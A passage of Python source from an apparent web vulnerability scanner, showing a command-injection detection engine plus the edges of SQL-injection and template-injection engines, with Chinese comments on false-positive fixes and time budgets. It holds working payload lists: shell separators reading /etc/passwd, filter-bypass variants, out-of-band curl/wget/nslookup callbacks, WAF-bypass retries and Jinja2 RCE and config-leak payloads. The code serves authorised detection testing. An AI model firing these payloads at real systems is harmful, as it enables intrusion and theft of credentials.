                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-联合查询({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'响应中包含数据库信息: {attack_text[:200]}',
                            'diff_ratio': 0.5,
                            'elapsed': elapsed,
                            'db_type': db_type,
                            'method': 'union_based'
                        }
                        break
            # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— 原 `except asyncio.TimeoutError` 恒不可达（async_get 超时是**返回值** status=0）；其语义已上移到本循环开头的 `is_timeout_result` 判定。
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"检测异常: {e}")
        # 2026-10-21：预算耗尽 break 后**返回已确认的 finding**（不再整份丢弃）。
        return _confirmed


# ============================================================
# CMDIEngine
# ============================================================
class CMDIEngine(BaseEngine):
    """命令注入检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 向命令类参数（cmd/exec/run/command/ping 等）注入分隔符/管道/反引号/命令替换 payload，基于回显特征、命令输出与 sleep/ping 时间基盲注判定；支持 interactsh 外带确认。
    - cannot_detect: 命令无回显且无外带通道时仅时间基盲注可判定、其它 payload 失效；WAF 转义或过滤元字符；输出被统一过滤抹平回显差异时可靠性下降。
    - 前置条件: 输入可到达系统命令拼接层（参数可注入点）；需要回显或时间延迟可观测／OOB 通道可用。
    """
    name = "cmdi"
    description = "命令注入检测引擎"

    priority_params = [
        "cmd", "exec", "command", "run", "ping", "traceroute",
        "dig", "nslookup", "host", "shell", "bash", "sh",
        "system", "passthru", "popen", "proc_open",
        "exec", "system", "shell_exec", "passthru"
    ]

    payloads = [
        (";id", "分号注入-id"),
        ("|id", "管道注入-id"),
        ("`id`", "反引号注入-id"),
        ("$(id)", "命令替换-id"),
        (";whoami", "whoami"),
        ("|whoami", "whoami管道"),
        (";uname -a", "系统信息"),
        ("|uname -a", "系统信息管道"),
        (";pwd", "当前目录"),
        ("|pwd", "当前目录管道"),
        (";echo test", "echo测试"),
        ("|echo test", "echo管道"),
        (";ls -la", "ls命令"),
        ("|ls -la", "ls管道"),
        (";ps aux", "ps命令"),
        ("|ps aux", "ps管道"),
        (";netstat -an", "netstat命令"),
        ("|netstat -an", "netstat管道"),
        (";ifconfig", "ifconfig命令"),
        ("|ifconfig", "ifconfig管道"),
        (";cat /etc/passwd", "cat passwd"),
        ("|cat /etc/passwd", "cat passwd管道"),
        (";id;", "多分号"),
        ("|id|", "多管道"),
        (";id|", "混合分隔"),
        ("|id;", "混合分隔反向"),
        (";id&&ls", "逻辑与"),
        (";id||ls", "逻辑或"),
        ("&id&ls", "Windows与"),
        ("&&id&&ls", "Windows双与"),
        (";${IFS}id", "IFS变量"),
        (";cat${IFS}/etc/passwd", "IFS+cat"),
        (";cat</etc/passwd", "重定向绕过"),
        (";cat$IFS/etc/passwd", "无空格"),
        (";%69%64", "URL编码"),
        (";$(echo%20id)", "echo+编码"),
        (";`echo%20id`", "反引号+编码"),
        (";id%0a", "换行绕过"),
        (";id%0d", "回车绕过"),
        (";id%09", "Tab绕过"),
        (";a=id;$a", "变量赋值"),
        (";eval id", "eval执行"),
        (";sh -c id", "sh执行"),
        (";bash -c id", "bash执行"),
        (";python -c 'import os;os.system(\"id\")'", "python执行"),
        (";perl -e 'system(\"id\")'", "perl执行"),
        ("&whoami", "Windows&"),
        ("&&whoami", "Windows&&"),
        ("|whoami", "Windows管道"),
        ("||whoami", "Windows或"),
        (";whoami", "Windows分号"),
        ("&ipconfig", "Windows ipconfig"),
        ("&systeminfo", "Windows systeminfo"),
        ("&ver", "Windows ver"),
        (";sleep 5", "sleep测试"),
        ("|sleep 5", "sleep管道"),
        (";ping -c 5 127.0.0.1", "ping测试"),
        ("|ping -c 5 127.0.0.1", "ping管道"),
        (";timeout /t 5", "Windows timeout"),
        ("&timeout /t 5", "Windows timeout&"),
        (";nslookup {{interactsh-domain}}", "DNS外带-nslookup"),
        ("|nslookup {{interactsh-domain}}", "DNS外带-管道"),
        (";dig {{interactsh-domain}}", "DNS外带-dig"),
    ]

    # 注意：只保留"强特征"——正常网页几乎不可能出现的命令输出特征。
    # 旧版包含 'bin'/'sys'/'man'/'total'/'USER'/'COMMAND'/'tcp' 等泛化词，
    # 曾导致 httpbin.org 主页（含 "httpbin" 字样）被误报为命令注入。
    CMD_OUTPUT_INDICATORS = [
        'uid=', 'gid=', 'groups=',
        'root:x:0:0:', 'nobody:x:', 'daemon:x:',
        'Linux version', 'GNU/Linux',
        'Ubuntu ', 'Debian ', 'CentOS ', 'Red Hat',
        'eth0', 'inet addr',
        'Mem:', 'Swap:',
        'LISTEN', 'ESTABLISHED',
        'Filesystem', 'Mounted on',
        'www-data',
        'Volume Serial Number', 'Directory of',
        'Active code page',
        'Host Name', 'OS Name', 'OS Version',
        'System Type', 'Processor(s)',
        'Total Physical Memory',
        'Available Physical Memory',
        'command not found', 'is not recognized',
        'permission denied',
        'cannot execute', 'failed to execute',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-21：统一预算口径（见文件头注释）——入口预算门 + 每请求超时收敛。
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= 0:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 CMDI 检测")
            return None

        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(
                    url, session=session,
                    timeout=_converge_timeout(5, _budget_left()),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)
        timeout = settings.timeout

        # 2026-10-21：参数探针属**前期成本**阶段（_is_cmd_param 恒 True）——
        # 预算不足时跳过它，不改变判据，只省请求。
        if _budget_left() >= _BUDGET_RESERVE_S:
            if not await self._is_cmd_param(url, param, parsed_query, session):
                self.log_debug(f"参数 {param} 不像命令参数，跳过 CMDI 检测")
                return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

        # 2026-10-21（capgap）：显式请求预算 —— 带内探针与带外回环**共用**
        # self.max_payloads 这一份额度。这里为带外预留 _OOB_RESERVE_SLOTS 发，
        # 带内相应收紧；额度不够带内跑满 _BUDGET_MIN_INBAND 发时直接不带外。
        _req_budget = int(self.max_payloads) if self.max_payloads else len(payloads)
        _oob_slots = 0
        if _req_budget > _BUDGET_MIN_INBAND:
            _oob_slots = min(_OOB_RESERVE_SLOTS, _req_budget - _BUDGET_MIN_INBAND)
            payloads = payloads[:max(_BUDGET_MIN_INBAND, _req_budget - _oob_slots)]
        self.log_debug(
            f"CMDI {param} 请求预算={_req_budget} 带内={len(payloads)} 带外预留={_oob_slots}"
        )

        # 2026-10-21：已确认的 finding 存局部变量，break 后统一 return。
        _confirmed: Optional[Dict] = None

        # 2026-11-09：WAF 阻断按 payload 族跟踪（同族被拦只放弃该族），
        # 避免"只拦 OR 族"的 WAF 顺手丢掉 AND/quote/time 族的真洞。
        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            # 2026-10-21：主循环预算门 —— 预算耗尽 break，已确认结果照样带回。
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(0.3)

            is_time_based = any(kw in payload.lower() for kw in ['sleep', 'ping -c', 'timeout /t'])
            # 2026-10-21：请求超时按剩余预算收敛（核心修复）。
            _base_timeout = 20 if is_time_based else timeout
            req_timeout = _converge_timeout(_base_timeout, _budget_left())
            # 超时被**预算截断**时不是「目标被 sleep 挂住」的证据 ⇒ 不据此判时间盲注。
            # 截断得不狠（≥ base 的一半）时语义仍成立 ⇒ 保留原判定。
            _timeout_truncated = req_timeout < (_base_timeout / 2.0)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                start_time = time.time()
                # 2026-10-25：注入请求**一律不重试**（原为 no_retry=is_time_based）。
                # 同 SQLi :812 的既有结论（docs/records/incidents/2026-09-19-n2-5xx-retry-sqli-miss.md）：
                # 重试只会把同一条判定请求放大 4 倍（1 + http_max_retries=3），且每次重试
                # 之间还有 2**attempt + U(0,2) 的指数退避 ⇒ 单 payload 在慢目标上耗时
                # ~11s（实测 0.2s 超时 ×4 次 + 退避 ≈ 10.9s），2 个 payload 即 22s+，
                # 直接撞穿 tests/test_engine_adversarial.py 的 30s 墙钟上限（实测 37.9s）。
                # 与「无回显/无外带时命令注入本就判不出」的能力边界一致：重试不增加证据，
                # 只增加出站请求数与耗时（fail-closed 场景下收益为 0）。
                attack_resp = await async_get(attack_url, session=session, timeout=req_timeout, no_retry=True)
                elapsed = time.time() - start_time

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— async_get 超时是**返回 status=0** 而非抛异常 ⇒ 原 `except asyncio.TimeoutError` 恒不可达；「状态码 0 就跳过」会把时间盲注的最强信号（请求被 SLEEP 挂住）当成"响应不稳定"丢弃 ⇒ 目标挂死时时间盲注类**命令注入**静默漏检。故必须在跳过之前显式判定。
                if is_timeout_result(attack_resp):
                    # 2026-11-08：**原实现直接产出 finding**（`命令注入-时间盲注疑似`，Medium），
                    # evidence 里自己写着「未通过 A/B 复核」—— 这是把未验证的观测当证据入库，
                    # 且 `break` 让下面 1706 行的 A/B 复核根本没机会跑。真实扫描里目标一旦慢/
                    # 被防火墙静默丢包，任何 `;sleep 5` payload 都会超时 ⇒ 100% 恒真误报。
                    # 现在：超时只是**线索**，必须走同一套 A/B 复核（延时 payload 两次都慢 +
                    # sleep 0 对照明显更快）才认；复核不通过一律不报（fail-closed）。
                    if is_time_based and not _timeout_truncated:
                        _v_ok, _v_slow, _v_fast = await self._verify_time_based_cmdi(
                            payload, url, param, parsed_query, session, compliant,
                            deadline=_deadline,
                        )
                        if _v_ok:
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'命令注入-时间盲注({desc})',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': (
                                    f"请求超时后 A/B 复核通过：延时 payload 两次平均 "
                                    f"{sum(_v_slow)/2:.1f}s，sleep 0 对照 {_v_fast:.1f}s"
                                ),
                                'time_based': True,
                                'timeout': True,
                                'time_verified': True,
                            }
                            break
                        self.log_debug(
                            f"请求超时但 A/B 复核未通过（延时 {_v_slow} / 对照 {_v_fast:.1f}s），"
                            f"按网络慢处理，不判时间盲注")
                        continue
                    if is_time_based and _timeout_truncated:
                        self.log_debug(
                            f"请求超时但超时被预算截断（{req_timeout}s < {_base_timeout}s），"
                            f"按预算截断处理，不判时间盲注"
                        )
                    self.log_debug(f"请求超时: {url}")

                # 准确率修复：服务器错误/限流/连接失败与 payload 无关，跳过
                if attack_status in (0, 429) or attack_status >= 500:
                    self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                    continue

                # 2026-10-18：上文只按状态码过滤，漏掉 status>0 但正文是**框架控制面哨兵**
                # 的形态（egress 护栏降级串等，见 base._TRANSPORT_SENTINEL_PREFIXES）。
                # 这类正文不是服务端输出，既不能当命令输出特征、也不能进 diff 比对
                # （has_response_diff 有第二层纵深防护）。**只收紧不放宽**。
                if not is_server_output(attack_status, attack_text):
                    self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    # 2026-11-09：族级 bail —— 同族被拦达阈值只放弃该族；多族被拦才放弃参数。
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if self._has_cmd_output(attack_text, _normal_text or "", payload):
                    evidence = self._extract_cmd_output(attack_text)
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-CMD执行({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"检测到命令输出: {evidence}",
                        'elapsed': elapsed,
                        'cmd_exec': True
                    }
                    break

                if is_time_based and elapsed > 4.0:
                    verified, slow_times, fast = await self._verify_time_based_cmdi(
                        payload, url, param, parsed_query, session, compliant,
                        deadline=_deadline,
                    )
                    if verified:
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'命令注入-时间盲注({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': (
                                f"延时 payload 两次平均 {sum(slow_times)/2:.1f}s，"
                                f"sleep 0 对照 {fast:.1f}s，差异显著（A/B 复核通过）"
                            ),
                            'elapsed': elapsed,
                            'time_based': True,
                            'time_verified': True
                        }
                        break
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-时间盲注疑似({desc})',
                        'severity': 'Medium',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (
                            f"单次延迟 {elapsed:.1f}s 但 A/B 复核未通过"
                            f"（延时 {slow_times} / 对照 {fast:.1f}s），可能为网络抖动"
                        ),
                        'elapsed': elapsed,
                        'time_based': True
                    }
                    break

                # 准确率修复：先剥离被回显的 payload 本身再比对
                # （回显型端点 /get /anything 会把 payload 原样返回，造成假差异）
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.2
                )
                # ⚠️ 2026-10-28 靶场实测：此处原本是 `if has_diff:` 就报
                # `命令注入-疑似`。**这是恒真判据**：把 `;id` 注入任意参数，
                # 只要页面回显该参数，长度必然变化。
                # 实测（hard_lab）：`/ssrf?url=` 被报成
                # `命令注入-疑似(分号注入-id)` —— 端点本身与命令注入无关。
                # 这已是本仓库第 6 处"长度变化即判漏洞"。
                #
                # 现在：必须出现**只有命令真被执行**才会有的回显，才能判"疑似"：
                #   `uid=…gid=…`（id）、`drwx`/`-rw-`（ls）、`Directory of`（dir）、
                #   Windows 卷序列号、`/bin/` 路径等。拿不到 ⇒ 不报。
                _cmd_ev = self._cmd_exec_evidence(attack_text, payload)
                if has_diff and _cmd_ev:
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-疑似({desc})',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且命中命令执行回显: {_cmd_ev}"),
                        'diff_ratio': diff_ratio,
                        'cmd_exec_evidence': _cmd_ev,
                    }
                    break
                if has_diff:
                    self.log_debug(
                        f"参数 {param} 长度变化 {diff_ratio:.1%} 但无命令执行回显 "
                        f"⇒ 不判命令注入")
                    continue

            # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— 原 `except asyncio.TimeoutError` 恒不可达（async_get 超时是**返回值** status=0）；其语义已上移到本循环开头的 `is_timeout_result` 判定。
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"CMDI 检测异常 {param}: {e}")

        # 2026-10-21：预算耗尽 break 后**返回已确认的 finding**（不再整份丢弃）。
        if _confirmed is not None:
            return _confirmed

        # 2026-10-21（capgap）：带内判定全部落空时，用带外回环做盲注确认。
        # 典型场景：命令参数不回显、无 sleep 延迟差（盲注），带内无任何可判定信号。
        # 复用 framework_zero_day_engines._run_oob_scan（同一 (engine,origin) 只跑一次）。
        # 注意：_budget_left 是本轮定义的闭包，必须调用取值（直接传函数对象会让
        # 预算闸门里的 float 比较抛 TypeError，被兜底 except 吞掉 → 带外确认静默失效）。
        if _oob_slots > 0:
            _oob = await self._try_oob_blind_confirm(
                url, param, parsed_query, session, _budget_left(), _oob_slots)
        else:
            _oob = None
        if _oob is not None:
            return _oob

        return _confirmed

    #: 命令执行回显特征 —— **只有命令真被执行**才可能出现。
    #: 为什么必须有这一层（2026-10-28 靶场实测）：原判据 `if has_diff:`
    #: （threshold=0.2）在任意回显参数上都成立 ⇒ `/ssrf?url=` 被报成
    #: `命令注入-疑似(分号注入-id)`。这是本仓库第 6 处"长度变化即判漏洞"。
    _CMD_EXEC_SIGNS = (
        # `id` 输出
        "uid=0(", "uid=33(", "uid=1000(", "uid=", "gid=", "groups=",
        # `ls -la` / `dir`
        "total 0", "drwxr-xr-x", "-rw-r--r--", "Directory of C:\\",
        "Volume in drive", "Volume Serial Number",
        # `whoami` / `hostname` / `pwd`
        "nt authority\\", "root:x:0:0",
        # `/etc/passwd` 被 `cat` 出来
        "daemon:/usr/sbin", "nobody:/nonexistent",
        # Windows `ver`
        "Microsoft Windows [Version",
        # 典型 shell 路径回显
        "/bin/bash", "/bin/sh", "/usr/bin/",
        # `uname -a`
        "GNU/Linux", "Darwin Kernel Version",
    )

    def _cmd_exec_evidence(self, attack_text: str, payload: str) -> str:
        """判断命令注入是否留下**命令执行回显**（而非单纯长度变化）。

        返回命中的特征（截断），找不到返回空串。

        关键：先把 payload 自身从响应里剥掉，避免"payload 含 `/bin/` 字样"
        被当成"命令执行回显"（`;id` 这类 payload 本身不含这些词，但
        `file:///bin/sh` 之类会）。
        """
        body = str(attack_text or "")
        if not body:
            return ""
        try:
            stripped = self.strip_payload_reflection(body, payload)
        except Exception:  # noqa: BLE001 - 剥离失败则用原文
            stripped = body
        low = str(stripped or "").lower()
        if not low:
            return ""
        for sign in self._CMD_EXEC_SIGNS:
            if sign.lower() in low:
                return sign[:60]
        return ""

    async def _try_oob_blind_confirm(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        budget_left: float,
        oob_slots: int = _OOB_RESERVE_SLOTS,
    ) -> Optional[Dict]:
        """带外回环确认盲打命令注入（带内无回显/无延迟差时的唯一可用信号）。

        fail-closed：
          1) 剩余预算不足（< _BUDGET_MIN_OOB_S）→ 直接放弃，不发任何请求；
          2) 没有可用的带外通道（本地回环未启用且远端 provider 不可用）→ 放弃；
          3) 请求额度不足（oob_slots<=0）→ 不发请求直接放弃；
          4) 任何异常 → 吞掉并返回 None，不影响带内已确认结果。
        """
        try:
            if not url or not param:
                return None
            if oob_slots <= 0:
                self.log_debug(f"CMDI 请求额度不足，跳过带外回环 {param}")
                return None
            if budget_left < _BUDGET_MIN_OOB_S:
                self.log_debug(f"预算不足（{budget_left:.1f}s < {_BUDGET_MIN_OOB_S}s），跳过 CMDI 带外回环 {param}")
                return None
            wait_s = int(min(_OOB_MAX_WAIT_S, max(1, budget_left - _BUDGET_RESERVE_S)))
            if wait_s < 3:
                return None
            from vulnclaw.core.oob_channel import maybe_enable_local_oob_for_target
            try:
                # 脱离编排器单跑（如离线/引擎直连探针）时本地监听器可能尚未拉起；
                # 对 loopback 类目标按需自建，不改变编排层既有行为。
                maybe_enable_local_oob_for_target(url)
            except Exception:  # noqa: BLE001
                pass
            from .framework_zero_day_engines import _run_oob_scan
            _all_templates = [
                ";curl -s {OBS_HTTP}",
                "|curl -s {OBS_HTTP}",
                "&& wget -q -O- {OBS_HTTP}",
                "`curl -s {OBS_HTTP}`",
            ]
            # 只用预留额度内的模板；额度 >=2 时取首尾两条（分隔符风格不同，
            # 覆盖面比连取前两条更宽），额度为 1 时只取首条。
            if oob_slots >= 2 and len(_all_templates) >= 2:
                templates = [_all_templates[0], _all_templates[-1]]
            else:
                templates = _all_templates[:max(0, oob_slots)]
            return await _run_oob_scan(
                "cmdi",
                url,
                param,
                parsed_query,
                session,
                templates,
                "命令注入",
                "带内判定未命中（无回显/无延迟差），经带外回环观察到目标服务器主动请求 OOB 探针地址，确认命令参数被执行",
                "改用白名单参数校验/禁用 shell 拼接；对外部输入使用参数化调用而非字符串拼接命令",
                oob_wait=wait_s,
            )
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"CMDI 带外回环确认异常 {param}: {e}")
            return None

    async def _verify_time_based_cmdi(
        self,
        payload: str,
        url: str,
        param: str,
        parsed_query: str,
        session,
        compliant: bool,
        deadline: Optional[float] = None,
    ):
        """A5 时间盲注 A/B 复核：延时 payload 连续两次都慢、且 sleep 0 对照明显更快，
        才认定是真实命令延时（time_verified），排除网络抖动导致的单次超时误报。
        返回 (是否实锤, 两次延时秒数列表, 对照秒数)。

        2026-10-21：预算感知 —— 每请求 timeout 按剩余预算收敛
        （min(base_timeout, max(1.0, 剩余预算))）；预算耗尽则不再发起 A/B 请求。
        """
        import time as _time

        # 2026-10-21：预算耗尽 ⇒ A/B 复核无从做起（物理慢段最后做），直接放弃。
        if deadline is not None and _budget_remaining(deadline) <= 0:
            self.log_debug(f"命令注入 A/B 复核预算耗尽（{param}），跳过")
            return False, [], 0.0

        slow_times = []
        for _ in range(2):
            if compliant:
                await asyncio.sleep(0.3)
            t0 = _time.time()
            try:
                await async_get(
                    build_attack_url(url, param, payload, parsed_query),
                    session=session,
                    timeout=_converge_timeout(20, _budget_remaining(deadline)),
                    no_retry=True
                )
            except Exception:  # noqa: BLE001
                pass  # 超时也计入"慢"
            slow_times.append(_time.time() - t0)

        zero_payload = re.sub(r'(?i)sleep\s+\d+', 'sleep 0', payload)
        if zero_payload == payload:
            zero_payload = re.sub(r'(?i)timeout\s*/t\s+\d+', 'timeout /t 0', payload)
        if compliant:
            await asyncio.sleep(0.3)
        t0 = _time.time()
        try:
            await async_get(
                build_attack_url(url, param, zero_payload, parsed_query),
                session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True
            )
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")
        fast = _time.time() - t0

        verified = (
            all(s > 4 for s in slow_times)
            and fast < 3
            and (sum(slow_times) / 2 - fast) > 3
        )
        return verified, slow_times, fast

    async def _is_cmd_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        cmd_indicators = ['cmd', 'exec', 'command', 'run', 'ping', 'traceroute', 'dig', 'nslookup', 'host', 'shell']
        if any(ind in param.lower() for ind in cmd_indicators):
            return True

        try:
            test_payload = ";echo test"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            if "test" in text:
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    def _has_cmd_output(self, text: str, normal_text: str = "", payload: str = "") -> bool:
        """判断响应中是否出现命令输出特征。

        准确率修复（两层防误报）：
        1. 基线对比：indicator 若在正常响应中已存在（如 "httpbin" 含 bin），不算命令输出；
        2. 回显排除：indicator 若出现在被回显的 payload 本身中（参数反射型目标），不算。
        """
        for indicator in self.CMD_OUTPUT_INDICATORS:
            if indicator not in text:
                continue
            if normal_text and indicator in normal_text:
                continue
            if payload and indicator in payload:
                continue
            return True
        return False

    def _extract_cmd_output(self, text: str) -> str:
        patterns = [
            r'uid=\d+\([^)]+\)',
            r'root:.*?:0:0:',
            r'Linux version [^,]+',
            r'Windows NT [\d.]+',
            r'PID\s+USER\s+',
            r'tcp\s+\d+\s+\d+',
            r'Filesystem\s+',
            r'Mem:\s+\d+',
            r'Host Name\s*:\s*[^\n]+',
            r'OS Name\s*:\s*[^\n]+',
        ]

        for pattern in patterns:
            match = re.search(pattern, text, re.I)
            if match:
                return match.group()[:100]

        lines = text.split('\n')
        for line in lines:
            for indicator in self.CMD_OUTPUT_INDICATORS:
                if indicator in line:
                    return line[:100]

        return text[:200]


# ============================================================
# SSTIEngine
# ============================================================
class SSTIEngine(BaseEngine):
    """SSTI 模板注入检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 依赖 L0 反射门禁确认参数值到达模板渲染层后，L1/L2 盲打 payload 匹配、L3 升级 RCE 实锤（注入确认或已暴露引擎签名时）；覆盖 Jinja2/Django/Twig/Freemarker/Smarty 等已知模板引擎签名。
    - cannot_detect: 参数值无回显（L0 反射门禁失败）则直接跳过；纯前端客户端模板注入；自定义模板引擎不在签名覆盖内；加密/压缩响应掩盖特征。
    - 前置条件: 参数值需在实际响应中回显（L0 门禁必过）；目标使用已知模板引擎或签名覆盖范围内。
    """

    name = "ssti"
    description = "SSTI 模板注入检测引擎"

    priority_params = [
        "name", "user", "template", "page", "view", "render",
        "include", "extend", "block", "content", "body",
        "title", "heading", "message", "greeting"
    ]

    ENGINE_SIGNATURES = {
        'Jinja2': ['{{', '{%', 'jinja', 'flask', 'django'],
        'Django': ['{{', '{%', 'django', 'csrf_token'],
        'Twig': ['{{', '{%', 'twig', 'symfony'],
        'Velocity': ['$!', '#set', 'velocity'],
        'Freemarker': ['${', '<#', 'freemarker'],
        'Smarty': ['{$', '{smarty', 'Smarty'],
        'Handlebars': ['{{', 'handlebars'],
        'Mustache': ['{{', 'mustache'],
        'EJS': ['<%=', 'ejs'],
        'Pug': ['#{', 'pug', 'jade'],
        'Nunjucks': ['{{', 'nunjucks'],
        'Thymeleaf': ['${', 'th:', 'thymeleaf'],
        'ERB': ['<%=', 'erb', 'rails'],
        'ASP': ['<%=', 'asp', 'aspx'],
        'Jade': ['#{', 'jade', 'pug'],
        'Mako': ['<%', 'mako', 'template'],
        'Pebble': ['pebble', '{{'],
    }

    L1_PAYLOADS = [
        ("{{7*7}}", "49", "Jinja2/Twig/Nunjucks"),
        ("${7*7}", "49", "Freemarker/Velocity"),
        ("{{7*'7'}}", "7777777", "Jinja2字符串乘法"),
        ("<%= 7*7 %>", "49", "ERB/ASP"),
        ("#{7*7}", "49", "Thymeleaf/Handlebars"),
        ("{{ 7 * 7 }}", "49", "Jinja2带空格"),
        ("{$smarty.now}", "\\d+", "Smarty时间戳"),
        ("{7*7}", "49", "Smarty算术"),
        ("@(7*7)", "49", "Velocity算术"),
        ('${"7"*7}', "7777777", "Mako字符串乘法"),
    ]

    # A4 二次复核对：用不同算式（1337*2→2674）排除“页面本就含该数字”的巧合误报。
    # 按 payload 前缀匹配对应语法形式；顺序敏感（"{{" 必须在 "{" 之前）。
    L1_VERIFY_PAIRS = [
        ("{{", "{{1337*2}}", "2674"),
        ("${", "${1337*2}", "2674"),
        ("<%=", "<%= 1337*2 %>", "2674"),
        ("#{", "#{1337*2}", "2674"),
        ("@(", "@(1337*2)", "2674"),
        ("{", "{1337*2}", "2674"),
    ]

    L2_PAYLOADS = [
        ("{{config}}", "SECRET_KEY", "Flask config"),
        ("{{settings}}", "SECRET_KEY", "Django settings"),
        ("{{app.config}}", "SECRET_KEY", "Flask app.config"),
        ("{{request.application}}", "config", "Flask request"),
        ("{{self.__dict__}}", "_TemplateReference__context", "Jinja2 self"),
        ("{{get_flashed_messages.__globals__}}", "__builtins__", "Flask globals"),
        ("{{url_for.__globals__}}", "current_app", "Flask url_for"),
        ("{{config.items()}}", "SECRET_KEY", "Flask config items"),
        ("{$smarty.version}", "Smarty", "Smarty版本"),
        ("${.lang}", "en", "Freemarker语言"),
        ("${.data_model}", "root", "Freemarker数据模型"),
    ]

    L3_PAYLOADS = [
        # --- Jinja2 / Flask / Django (Python) ---
        ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", "uid=", "Jinja2 RCE(cycler)"),
        ("{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}", "uid=", "Jinja2 RCE(config)"),
        ("{{ ''.__class__.__mro__[1].__subclasses__() }}", "subprocess", "Jinja2 RCE(subclasses)"),
        ("{{ request.application.__self__._get_data_for_json.__globals__['json'].loads }}", "json", "Flask RCE"),
